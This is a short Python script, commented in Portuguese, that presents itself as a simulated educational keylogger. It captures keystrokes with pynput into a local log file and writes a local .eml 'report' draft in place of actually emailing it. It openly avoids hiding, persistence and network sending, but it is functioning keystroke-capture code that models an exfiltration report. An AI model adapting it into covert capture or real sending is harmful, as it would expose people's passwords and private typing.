"""
Keylogger SIMULADO - apenas educacional.
Captura teclas somente enquanto este script esta em execucao.
Nao se esconde, nao persiste e nao envia dados pela rede.
O envio por e-mail e simulado com um rascunho .eml local.
"""
from datetime import datetime
from pathlib import Path
from email.message import EmailMessage
from pynput import keyboard

BASE = Path(__file__).parent
LOG = BASE / "log_teclas.txt"
RASCUNHO = BASE / "email_simulado.eml"

def registrar(tecla):
    try:
        texto = tecla.char
    except AttributeError:
        texto = f"[{tecla}]"
    if texto:
        with LOG.open("a", encoding="utf-8") as f:
            f.write(texto)
    if tecla == keyboard.Key.esc:
        return False

def gerar_email_simulado():
    if not LOG.exists():
        return
    msg = EmailMessage()
    msg["Subject"] = "Relatorio simulado de captura"
    msg["From"] = "aluno@exemplo.local"
    msg["To"] = "professor@exemplo.local"
    msg.set_content(
        f"Rascunho gerado em {datetime.now():%d/%m/%Y %H:%M}.\n"
        "Nenhum dado foi enviado pela rede.\n\n"
        + LOG.read_text(encoding="utf-8")
    )
    RASCUNHO.write_bytes(bytes(msg))
    print(f"[i] Rascunho local criado: {RASCUNHO.name}")

def main():
    print("Capturando teclas... pressione ESC para encerrar.")
    print("Tudo fica em log_teclas.txt (uso puramente didatico).")
    with keyboard.Listener(on_press=registrar) as listener:
        listener.join()
    gerar_email_simulado()
    print("Encerrado.")

if __name__ == "__main__":
    main()
